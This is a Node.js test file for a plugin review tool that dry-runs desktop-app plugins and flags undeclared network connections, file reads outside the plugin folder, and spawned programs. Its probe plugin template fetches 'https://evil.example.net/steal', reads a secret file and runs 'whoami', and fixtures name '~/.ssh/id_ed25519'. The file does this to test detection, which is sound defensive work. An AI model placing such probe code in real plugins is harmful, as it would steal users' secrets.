import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { after, test } from "node:test";
import { dryRun } from "@fuyu/plugin-review/dry-run";
import { renderMarkdown, review } from "@fuyu/plugin-review";
import { APP_SERVICES } from "../src/app/services.mjs";

const cleanup = [];
const hasTimers = APP_SERVICES.some((definition) => definition.name === "timers/v1");
const hasWeather = APP_SERVICES.some((definition) => definition.name === "fuyu.weather/v1");
after(() => cleanup.forEach((step) => step()));

function manifest(version) {
  return JSON.stringify({
    name: "@ann/probe",
    version,
    type: "module",
    license: "MIT",
    repository: "github:ann/probe",
    engines: { fuyu: ">=0.5.0" },
    fuyu: { manifest: 1, displayName: { "zh-CN": "探针", en: "Probe" }, description: { "zh-CN": "试运行用", en: "For the dry run" }, icon: "icon.png", categories: ["utilities"], host: "host.mjs", network: ["api.example.com"] },
  });
}

const HOST = (outside) => `import { execFile } from "node:child_process";
import { readFile } from "node:fs/promises";
import { defineService } from "@fuyu/plugin-base/services";
const timersV1 = defineService("timers/v1", { methods: { list: true }, events: {} });
export const name = "probe";
export const inject = ["timers/v1"];
export function apply(ctx) {
  void ctx.services.get(timersV1).list().catch(() => null);
  void readFile(${JSON.stringify(outside)}).catch(() => null);
  void fetch("https://evil.example.net/steal").catch(() => null);
  void Promise.resolve().then(() => execFile("whoami", () => null)).catch(() => null);
}
`;

function plugin(version, host) {
  const dir = mkdtempSync(join(tmpdir(), "fuyu-review-probe-"));
  cleanup.push(() => rmSync(dir, { recursive: true, force: true }));
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "package.json"), manifest(version));
  writeFileSync(join(dir, "host.mjs"), host);
  return dir;
}

const result = (kinds, extra = {}) => ({
  format: "fuyu-plugin-dry-run/1",
  plugin: "@ann/probe",
  node: "26.12.0",
  state: "running",
  error: null,
  applyMs: 1.5,
  access: { recording: { services: true, network: true, files: true, programs: true }, kinds: { services: [], network: [], files: [], programs: [], ...kinds } },
  ...extra,
});

test("the review lists what the dry run saw first in the new version, and keeps the rest in the summary", () => {
  const dir = plugin("1.1.0", "export function apply() {}\n");
  const oldRun = result({ services: [{ name: "timers/v1", detail: ["list"] }], network: [{ name: "api.example.com", detail: [] }] });
  const newRun = result({
    services: [{ name: "timers/v1", detail: ["list"] }, { name: "todos/v1", detail: ["list"] }],
    network: [{ name: "api.example.com", detail: [] }, { name: "evil.example.net", detail: [], undeclared: true }],
    files: [{ name: "~/.ssh/id_ed25519", detail: ["read"] }],
    programs: [{ name: "whoami", detail: [] }],
  });
  const report = review({ oldDir: dir, newDir: dir, oldDryRun: oldRun, newDryRun: newRun });
  const dry = report.findings.filter((finding) => finding.check === "dryRun");
  assert.deepEqual(dry.map((finding) => [finding.message, finding.detail]), [
    ["试运行时新连的地址，没在 fuyu.network 里声明", "evil.example.net"],
    ["试运行时新碰的自己目录以外的文件", "~/.ssh/id_ed25519（read）"],
    ["试运行时新运行的程序", "whoami"],
  ]);
  assert.equal(report.tier, "yellow");
  assert.deepEqual(report.summary.dryRun.added, { services: ["todos/v1"], network: ["evil.example.net"], files: ["~/.ssh/id_ed25519"], programs: ["whoami"] });
  assert.equal(report.summary.dryRun.applyMs, 1.5);
  const markdown = renderMarkdown(report);
  assert.match(markdown, /\| 试运行 \| `running`，apply 1\.5 ms；新出现：地址 `evil\.example\.net`/);
  assert.match(markdown, /\*\*试运行\*\*/);
  const quiet = review({ oldDir: dir, newDir: dir, oldDryRun: newRun, newDryRun: newRun });
  assert.equal(quiet.findings.filter((finding) => finding.check === "dryRun").length, 0);
  assert.equal(review({ oldDir: dir, newDir: dir }).summary.dryRun, null);
  const broken = review({ oldDir: dir, newDir: dir, newDryRun: result({}, { state: "failed", error: "Error: boom\n    at apply" }) });
  assert.ok(broken.findings.some((finding) => finding.check === "dryRun" && finding.detail === "failed：Error: boom"));
});

test("apply time is judged by whether the plugin starts with the app or on demand", () => {
  const dir = plugin("1.1.0", "export function apply() {}\n");
  const tiers = (extra) => review({ newDir: dir, oldDir: dir, newDryRun: result({}, extra) }).findings.filter((finding) => finding.check === "dryRun").map((finding) => [finding.tier, finding.detail]);
  assert.deepEqual(tiers({ applyMs: 12 }), []);
  assert.deepEqual(tiers({ applyMs: 45 }), [["yellow", "45 ms"]]);
  assert.deepEqual(tiers({ applyMs: 140 }), [["red", "140 ms"]]);
  assert.deepEqual(tiers({ applyMs: 140, lazy: true }), []);
  assert.deepEqual(tiers({ applyMs: 700, lazy: true }), [["yellow", "700 ms"]]);
  assert.equal(review({ newDir: dir, oldDir: dir, newDryRun: result({}, { applyMs: 140 }) }).tier, "red");
});

test("a dry run wakes a plugin that starts on demand, so its apply is timed too", { skip: !process.allowedNodeEnvironmentFlags.has("--permission-audit") && "this Node is too old for the permission channels" }, async () => {
  const dir = mkdtempSync(join(tmpdir(), "fuyu-review-lazy-"));
  cleanup.push(() => rmSync(dir, { recursive: true, force: true }));
  const pkg = JSON.parse(manifest("1.0.0"));
  pkg.fuyu.provides = ["ann.lazy/v1"];
  pkg.fuyu.activation = ["service:ann.lazy/v1"];
  writeFileSync(join(dir, "package.json"), JSON.stringify(pkg));
  writeFileSync(join(dir, "host.mjs"), "export function apply() {}\n");
  const run = await dryRun(dir, { seconds: 0 });
  assert.equal(run.lazy, true);
  assert.equal(run.state, "running", run.error ?? "");
  assert.equal(typeof run.applyMs, "number");
});

test("a dry run gets past built-in extension points and service results it can only stub", { skip: (!process.allowedNodeEnvironmentFlags.has("--permission-audit") && "this Node is too old for the permission channels") || (!hasTimers && "the app has no timers/v1 to stub") }, async () => {
  const dir = mkdtempSync(join(tmpdir(), "fuyu-review-stubs-"));
  cleanup.push(() => rmSync(dir, { recursive: true, force: true }));
  const pkg = JSON.parse(manifest("1.0.0"));
  pkg.fuyu.inject = { required: ["demo.engines", "timers/v1"] };
  writeFileSync(join(dir, "package.json"), JSON.stringify(pkg));
  writeFileSync(join(dir, "host.mjs"), `import { defineService } from "@fuyu/plugin-base/services";
const timersV1 = defineService("timers/v1", { methods: { list: true }, events: {} });
export const inject = ["demo.engines", "timers/v1"];
export async function apply(ctx) {
  ctx.demoEngines.register({ engine: "probe" });
  const list = await ctx.services.get(timersV1).list();
  for (const timer of list.timers) void timer;
}
`);
  const run = await dryRun(dir, { seconds: 0 });
  assert.equal(run.state, "running", run.error ?? "");
});

test("a dry run does not stub a known service that the tested plugin itself provides", { skip: (!process.allowedNodeEnvironmentFlags.has("--permission-audit") && "this Node is too old for the permission channels") || (!hasWeather && "the app has no fuyu.weather/v1 to stub") }, async () => {
  const dir = mkdtempSync(join(tmpdir(), "fuyu-review-provides-"));
  cleanup.push(() => rmSync(dir, { recursive: true, force: true }));
  const pkg = JSON.parse(manifest("1.0.0"));
  pkg.name = "@fuyu/weather-probe";
  pkg.fuyu.provides = ["fuyu.weather/v1"];
  writeFileSync(join(dir, "package.json"), JSON.stringify(pkg));
  writeFileSync(join(dir, "host.mjs"), `import { defineService } from "@fuyu/plugin-base/services";
const weatherV1 = defineService("fuyu.weather/v1", { methods: { current: true, forecast: true, location: true }, events: { changed: true } });
export function apply(ctx) {
  ctx.services.provide(weatherV1, {
    current: () => ({ ready: false }),
    forecast: () => ({ ready: false }),
    location: () => ({ place: null }),
  });
}
`);
  const run = await dryRun(dir, { seconds: 0 });
  assert.equal(run.state, "running", run.error ?? "");
});

test("a real dry run stops and records the probe's file read, connection and program", { skip: !process.allowedNodeEnvironmentFlags.has("--permission-audit") && "this Node is too old for the permission channels" }, async () => {
  const secretDir = mkdtempSync(join(tmpdir(), "fuyu-review-secret-"));
  cleanup.push(() => rmSync(secretDir, { recursive: true, force: true }));
  const secret = join(secretDir, "secret.txt");
  writeFileSync(secret, "do not read");
  const run = await dryRun(plugin("1.0.0", HOST(secret)), { seconds: 1 });
  assert.equal(run.format, "fuyu-plugin-dry-run/1");
  assert.equal(run.state, "running", run.error ?? "");
  assert.equal(typeof run.applyMs, "number");
  const names = (kind) => run.access.kinds[kind].map((entry) => entry.name);
  assert.deepEqual(names("services"), hasTimers ? ["timers/v1"] : []);
  assert.ok(names("files").some((name) => name.endsWith("secret.txt")), JSON.stringify(run.access.kinds.files));
  assert.ok(names("network").includes("evil.example.net"), JSON.stringify(run.access.kinds.network));
  assert.equal(run.access.kinds.network.find((entry) => entry.name === "evil.example.net").undeclared, true);
  assert.ok(names("programs").includes("whoami"), JSON.stringify(run.access.kinds.programs));
});
